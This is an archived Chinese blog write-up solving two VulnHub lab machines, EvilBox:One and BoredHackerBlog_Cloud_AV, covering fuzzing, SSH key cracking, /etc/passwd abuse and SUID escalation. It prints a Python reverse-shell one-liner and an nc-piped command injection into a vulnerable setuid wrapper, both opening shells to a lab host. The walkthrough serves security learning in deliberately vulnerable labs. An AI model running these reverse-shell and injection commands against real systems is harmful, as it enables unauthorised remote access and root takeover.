---
title: Vuln EvilBox:One & BoredHackerBlog_Cloud_AV
author: zsm
blog_name: Zsm's blog
blog_url: https://www.zhuangsanmeng.xyz/
source_url: https://www.zhuangsanmeng.xyz/posts/vuln_hmv1
published_at: '2024-12-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- zsm
- CTF
- Crypto
- 密码学
- Web安全
- 渗透测试
- writeup
- 开发笔记
- vuln
summary: Vuln EvilBox:One & BoredHackerBlog_Cloud_AV wp
license: 版权归原作者所有
content_hash: sha256:b35b739b4508dbf622f40d84d996bd02af2589d34d843c6e10de5bb6e66fa867
---

> **原文标题**：Vuln EvilBox:One & BoredHackerBlog_Cloud_AV
> **作者 / 博客**：zsm（[Zsm's blog](https://www.zhuangsanmeng.xyz/)）
> **原文链接**：<https://www.zhuangsanmeng.xyz/posts/vuln_hmv1>
> **发布日期**：2024-12-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Vuln EvilBox:One & BoredHackerBlog_Cloud_AV

2024-12-12

[渗透](/archive/?category=%E6%B8%97%E9%80%8F)

/

 [vuln](/archive/?tag=vuln)

582 字

3 分钟

## EvilBox: One

### 靶场链接

<https://www.vulnhub.com/entry/evilbox-one,736/>

#### 日常扫描

![image.png](./images/01.webp)

发现这玩意靶机（这个需要自己配置一下网卡）
nmap扫描端口

![image-1.png](./images/02.webp)

没有用，dis或者是dirb扫一下

![image-2.png](./images/03.webp)

发现这几个，一个一个点进去看一眼，<http://192.168.64.4/secret/> 网页是纯白的，

![image-4.png](./images/04.webp)

#### 爆破

扫一下尾缀发现真有.php，bp抓包看一下

![image-5.png](./images/05.webp)

用fuzz爆破一下，

![image-6.png](./images/06.webp)

发现
mowree:x:1000:1000,,,:/home/mowree:/bin/bash
可能是ssh的用户，页面上去看一样是密码，gpt格式化一下

![image-7.png](./images/07.webp)

john去爆破私钥

> python /usr/share/john/ssh2john.py id_rsa > hash
> john hash

得到密码是unicorn

#### ssh提权

![image-8.png](./images/08.webp)

ssh上去

![image-9.png](./images/09.webp)

发现/etc/passwd可以修改，直接openssl passwd -1生成密码，然后把root后面的x改了，还有一个方法可以用<https://blog.csdn.net/weixin_46700042/article/details/108813878>
linpeas过两天考完试再学学怎么用（）

## BoredHackerBlog_Cloud_AV

### 靶场链接

<https://www.vulnhub.com/entry/boredhackerblog-cloud-av,453/>

#### 日常扫描

![BoredHackerBlog_Cloud_AV.png](./images/10.webp)

发现靶机，nmap启动

![BoredHackerBlog_Cloud_AV1.png](./images/11.webp)

有个http服务页面，上去看一眼

#### sql注入/密码爆破

![BoredHackerBlog_Cloud_AV2.png](./images/12.webp)

登陆框页面，sql注入/密码爆破都可以，当然了，身为密码手，直接弱密钥试试，password直接进去了（）

![BoredHackerBlog_Cloud_AV3.png](./images/13.webp)

#### 反弹shell

里面还有个框，试一下管道符拼接，没啥用，有python，直接反弹shell扔进去

> 1|python -c ‘import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((“192.168.64.3”,4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([“/bin/sh”,“-i”]);’

本地开nc监听一下

![BoredHackerBlog_Cloud_AV4.png](./images/14.webp)

有个.app和.sql，可能是账号密码什么的，直接拉取到本地

![BoredHackerBlog_Cloud_AV5.png](./images/15.webp)

![BoredHackerBlog_Cloud_AV6.png](./images/16.webp)

![BoredHackerBlog_Cloud_AV7.png](./images/17.webp)

发现是密码，靶机有22端口，看看能不能ssh，尝试爆破后没有用
查了一下应该是suid提权（）

> find / -perm /4000 -type f 2>/dev/null

![BoredHackerBlog_Cloud_AV8.png](./images/18.webp)

发现scanner这个，刚才用过，可能还是在这里，进入文件夹，看一下权限

![BoredHackerBlog_Cloud_AV9.png](./images/19.webp)

发现root了，甚至有个.c文件，看看

```
#include <stdio.h>
int main(int argc, char *argv[]){char *freshclam="/usr/bin/freshclam";
if (argc < 2){printf("This tool lets you update antivirus rules\nPlease supply command line arguments for freshclam\n");return 1;}
char *command = malloc(strlen(freshclam) + strlen(argv[1]) + 2);sprintf(command, "%s %s", freshclam, argv[1]);setgid(0);setuid(0);system(command);return 0;
}
```

我们需要注意的是ClamAV是一个linux的病毒扫描软件。freshclam相当于是一个更新clamav的病毒库的功能。同时对输入的参数进行的长度的限制，同时要求必须有参数的传入。这玩意参数会扔到system执行，那么反弹shell试试

> ./update_cloudav “aasff | nc 192.168.64.3 5000 | /bin/bash | nc 192.168.64.3 6000”

连上去之后发现是root

![BoredHackerBlog_Cloud_AV10.png](./images/20.webp)

![BoredHackerBlog_Cloud_AV11.png](./images/21.webp)

Vuln EvilBox:One & BoredHackerBlog_Cloud_AV

<https://www.zhuangsanmeng.xyz/posts/vuln_hmv1/>

作者

zsm

发布于

2024-12-12

许可协议

MIT

部分信息可能已经过时

[moectf2024_crypto](/posts/moectf2024_crypto/) [Vuln AdmX_new & Empire_LupinOne](/posts/vuln_hmv2/)

[豫ICP备2024048128号-1](https://beian.miit.gov.cn/)

NORMAL | © 2026 zsm |     main

utf-8 | astro  | [RSS](/rss/) [Atom](/atom/) [Sitemap](/sitemap-index.xml)
